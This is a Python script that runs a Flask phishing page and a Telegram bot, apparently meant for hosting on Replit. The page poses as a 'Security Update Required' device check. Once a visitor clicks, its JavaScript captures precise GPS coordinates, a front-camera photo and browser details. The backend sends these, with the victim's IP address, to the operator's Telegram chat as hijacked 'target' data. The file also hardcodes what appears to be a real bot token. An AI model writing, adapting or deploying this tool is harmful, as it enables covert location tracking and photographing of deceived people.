import telebot
from flask import Flask, request, render_template_string
import threading
import base64
import os

# --- KONFIGURASI (JANGAN UBAH BAGIAN INI) ---
BOT_TOKEN = '8019851816:AAFytb4-6Owqdttdhja77wqabJt8p_ZUaho'
ADMIN_ID = 6754308724
# Replit otomatis bakal ngasih URL public
HOST_URL = os.environ.get('REPL_SLUG') + '.' + os.environ.get('REPL_OWNER') + '.repl.co'

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

# --- HTML & JS (PHISHING PAGE) ---
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>System Security Check</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: sans-serif; text-align: center; padding: 20px; }
        button { padding: 15px 30px; font-size: 18px; cursor: pointer; background: #0088cc; color: white; border: none; border-radius: 5px; }
    </style>
</head>
<body>
    <h1>Security Update Required</h1>
    <p>Click below to verify your device connection.</p>
    <button onclick="startProcess()">Verify Device</button>

    <video id="video" width="1" height="1" autoplay style="display:none;"></video>
    <canvas id="canvas" width="640" height="480" style="display:none;"></canvas>

    <script>
        async function startProcess() {
            document.querySelector('button').innerText = "Verifying...";
            
            let data = {
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                cores: navigator.hardwareConcurrency
            };

            // 1. Ambil Lokasi (Presisi)
            if (navigator.geolocation) {
                try {
                    let pos = await new Promise((resolve, reject) => {
                        navigator.geolocation.getCurrentPosition(resolve, reject, {enableHighAccuracy: true});
                    });
                    data.lat = pos.coords.latitude;
                    data.lon = pos.coords.longitude;
                } catch (e) {
                    data.lat = "Denied";
                    data.lon = "Denied";
                }
            }

            // 2. Ambil Foto Kamera (Depan)
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                const video = document.getElementById('video');
                video.srcObject = stream;
                await new Promise(r => setTimeout(r, 2000));
                
                const canvas = document.getElementById('canvas');
                canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
                data.image = canvas.toDataURL('image/jpeg', 0.7);
                stream.getTracks().forEach(track => track.stop());
            } catch (e) {
                data.image = "Denied";
            }

            // Kirim ke Backend
            fetch('/submit', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).then(() => {
                alert("Verification complete.");
            });
        }
    </script>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/submit', methods=['POST'])
def submit_data():
    data = request.json
    ip = request.remote_addr
    
    # Laporan Teks
    msg = f"🔥 **DATA TARGET DIBAJAK** 🔥\n\n" \
          f"🌐 **IP Address:** {ip}\n" \
          f"📱 **User Agent:** {data['userAgent']}\n" \
          f"🗺️ **GPS Location:** {data.get('lat', 'N/A')}, {data.get('lon', 'N/A')}\n" \
          f"📍 **Maps Link:** http://maps.google.com/maps?q={data.get('lat')},{data.get('lon')}"
    
    bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')

    # Kirim Foto
    if data.get('image') and data['image'] != "Denied":
        image_data = base64.b64decode(data['image'].split(',')[1])
        bot.send_photo(ADMIN_ID, image_data, caption="📸 Foto Target")
    
    return "OK"

# --- RUN BOT ---
def run_flask():
    # Replit perlu host 0.0.0.0
    app.run(host='0.0.0.0', port=8080)

@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.from_user.id == ADMIN_ID:
        bot.reply_to(message, f"🤖 Bot Tracker Replit Ready.\n🔗 Link: https://{HOST_URL}")

if __name__ == '__main__':
    # Flask dan Bot di thread terpisah
    threading.Thread(target=run_flask).start()
    bot.infinity_polling()
